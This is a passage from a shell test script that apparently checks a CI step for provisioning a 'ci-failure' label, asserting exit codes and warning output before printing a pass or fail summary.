  assert_eq "$RC" 0 "exit code"
  assert_contains "$STDOUT" 'label present: ci-failure' "stdout"
  assert_lacks "$STDOUT" '::warning::' "stdout"

  run_labels forbidden fail
  assert_eq "$RC" 0 "exit code"
  assert_contains "$STDOUT" "::warning::could not provision label 'ci-failure'" "stdout"
fi

# -------------------------------------------------------------------- report
if [ "$failures" -eq 0 ]; then
  printf 'PASS: auto-fix-dedup (%d assertion(s))\n' "$checks"
else
  printf 'auto-fix-dedup: %d assertion(s) FAILED out of %d.\n' "$failures" "$checks"
  exit 1
fi
